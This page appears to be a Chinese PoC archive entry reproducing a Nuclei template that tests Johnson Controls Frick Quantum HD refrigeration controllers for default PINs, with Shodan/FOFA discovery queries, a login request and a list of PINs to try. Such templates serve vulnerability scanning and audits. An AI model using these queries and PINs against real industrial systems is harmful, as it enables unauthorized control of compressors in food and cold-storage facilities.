---
title: 'johnson-controls-default-login: Johnson Controls Frick Quantum HD Compressors - Default Login'
cve: ''
severity: 高危
type: ''
vendor: johnson-controls
product: frick-quantum-hd
published: '2026-09-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/johnson/johnson-controls-default-login.yaml
biupoc_url: https://poc.biu.life/ti/truXmz9h2WIvN8WtLAC04LY1uYPvGAtrx3wXPJaB6jUZKiIkUDDYoCczBFAGsqcl1z9iH98ya6TI22hzkkeyrhb6Qo8CvjxjfSHoi1CpD0SYnIiZMmvXPAg-_8p2Z0ATlp2yhQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/johnson/johnson-controls-default-login.yaml
---

# johnson-controls-default-login: Johnson Controls Frick Quantum HD Compressors - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/truXmz9h2WIvN8WtLAC04LY1uYPvGAtrx3wXPJaB6jUZKiIkUDDYoCczBFAGsqcl1z9iH98ya6TI22hzkkeyrhb6Qo8CvjxjfSHoi1CpD0SYnIiZMmvXPAg-_8p2Z0ATlp2yhQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：frick-quantum-hd
- **收录日期**：2026-09-01
- **PoC 状态**：Public

## 描述

Detected Johnson Controls Frick Quantum HD Compressor control panels are accessible with default PIN credentials. These are industrial refrigeration controllers used in cold storage and food processing facilities. Default PINs allow full control of the compressor system.

## PoC

```yaml
id: johnson-controls-default-login

info:
  name: Johnson Controls Frick Quantum HD Compressors - Default Login
  author: mister-joe
  severity: high
  description: |
    Detected Johnson Controls Frick Quantum HD Compressor control panels are accessible with default PIN credentials. These are industrial refrigeration controllers used in cold storage and food processing facilities. Default PINs allow full control of the compressor system.
  reference:
    - https://www.johnsoncontrols.com/industrial-refrigeration/frick-control-panels-and-control-systems/quantum-hd-industrial-refrigeration-control-panel
  classification:
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 6
    vendor: johnson-controls
    product: frick-quantum-hd
    shodan-query: http.headers:"PrimeUnity"
    fofa-query: header="PrimeUnity" || body="Quantum HD"
  tags: default-login,iot,ics,scada,johnson-controls,frick

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        {"pin":"{{password}}"}

    attack: pitchfork
    payloads:
      password:
        - 1
        - 2
        - 3
        - 10
        - 20
        - 30

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "Authorized")'
          - 'contains_all(header, "PrimeUnity","Sessionid")'
        condition: and
# digest: 4a0a0047304502204843e28c2df97352bbef4d9657e17dae1c7c03b9c8baa53d698bb2e6563dde6c022100cdf07e25b773629b235a6013eb6ee9b3ba5aedc4dbb41b336223b482208ab710:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_johnson-controls-default-login-johnson-controls-frick-quantum-hd-compressors-default-login.yaml`](../../pocs/2026/2026_johnson-controls-default-login-johnson-controls-frick-quantum-hd-compressors-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/johnson/johnson-controls-default-login.yaml
